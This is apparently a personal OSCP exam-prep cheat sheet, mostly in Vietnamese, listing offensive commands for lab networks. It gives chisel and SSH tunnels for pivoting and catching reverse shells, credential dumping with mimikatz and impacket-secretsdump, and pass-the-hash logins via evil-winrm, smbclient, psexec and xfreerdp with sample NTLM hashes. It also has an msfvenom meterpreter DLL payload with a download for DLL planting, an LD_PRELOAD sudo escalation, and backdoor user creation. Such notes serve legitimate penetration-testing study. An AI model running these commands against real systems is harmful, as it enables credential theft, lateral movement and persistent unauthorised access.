# checklistoscp
oscp
I. Kỹ thuật tunnel:

kali: chisel server -p 8001 --reverse
dmz terminal 1: chisel client KALI:8001 R:1080:socks R:127.0.0.1:1082:127.0.0.1:1081 0.0.0.0:6666:127.0.0.1:4444
dmz terminal 2: chisel server -p 9002 --reverse
internal: chisel client DMZ:9002 R:1081:socks 0.0.0.0:7777:127.0.0.1:6666


từ máy kali:
sử dụng proxychains4 (cổng 1080) => có thể quét đc mạng vùng internal; muốn lấy revershell từ 1 máy internal về kali thì cấu hình gửi đến ip dmz cổng 6666. thì máy kali sẽ nhận đc ở cổng 4444

sử dụng proxychains4 (cổng 1082) => có thể quét đc mạng vùng AD, muốn lấy revershell từ 1 máy AD về kali thì cấu hình gửi đến ip internal cổng 7777. thì máy kali sẽ nhận đc ở cổng 4444





Kali:
ssh root@DMZ -D 1080 -N -f => quét được vùng Internal proxychains4 -q -f ~/int.conf arp -a (file dmz.conf sẽ cấu hình socks5 127.0.0.1 1080)
ssh root@DMZ -R 5555:127.0.0.1:6666 => khi có kết nối nào đến cổng 5555 trên dmz, thì sẽ được chuyển về cổng 6666 trên máy kali. <cái này để lấy revershell từ máy internal về máy kali>

ssh root@DMZ -L 2222:INTER:22 -N -f -> có thể ssh đến được con máy internal  

ssh root@127.0.0.1 -p 2222 -D 1082 -N -f => quét được vùng AD proxychains4 -q -f ~/AD.conf arp -a (file dmz.conf sẽ cấu hình socks5 127.0.0.1 1082)

ssh root@127.0.0.1 -p 2222 -R 5566:127.0.0.1:6677

II. Kỹ thuật windows
- Sử đụng impacket-secretsdump để Extract thông tin từ SAM và SYSTEM:
sudo impacket-secretsdump -sam SAM -system SYSTEM LOCAL

- Sử dụng evil-winrm 
evil-winrm -i 192.168.187.111 -u m.hayes -H b18a81d5e839a99e7b8c666a7b072e77

- Sử dungh mimikatz
.\mimikatz.exe
privilege::debug
sekurlsa::logonpasswords
lsadump::sam
token::elevate

- smbclient
smbclient \\\\192.168.50.212\\secrets -U administrator --pw-nt-hash b18a81d5e839a99e7b8c666a7b072e77
get secrets.txt

- impacket-psexec -hashes aad3b435b51404eeaad3b435b51404ee:43e80f89fd78a5d1c131b55a1becfd3b Administrator@192.168.50.212


curl.exe -o C:\ProgramData\SyncEngine\extra\synccore.dll http://192.168.187.129/synccore.dll


# Dùng Password
proxychains -q -f ~/ad.conf xfreerdp /v:<IP_Đích> /u:user /p:'password' /cert:ignore /dynamic-resolution

# Dùng Hash (Restricted Admin Mode - phải bật sẵn trên máy đích)
proxychains -q -f ~/ad.conf xfreerdp /v:<IP_Đích> /u:Administrator /pth:<NTLM_HASH> /cert:ignore /dynamic-resolution



Tạo user Linux:
sudo adduser poc
sudo usermod -aG sudo poc


python3 -c 'import pty; pty.spawn("/bin/bash")'

rsync -av --list-only rsync://192.168.187.137/

gcc -fPIC -shared -o a.so a.c -nostartfiles


sudo LD_PRELOAD=/tmp/a.so /usr/sbin/cloudsvc


msfvenom -p windows/meterpreter/reverse_tcp  LHOST=10.0.2.5 LPORT=4444 -f dll -o synccore.dll

https://www.stationx.net/how-to-use-ligolo-ng/


https://github.com/BlessedRebuS/OSCP-Pentesting-Cheatsheet

https://app.notion.com/p/Flow-2026-OSCP-3aefc7553bcc80b2b828d6b5d6edfd1b?pvs=11


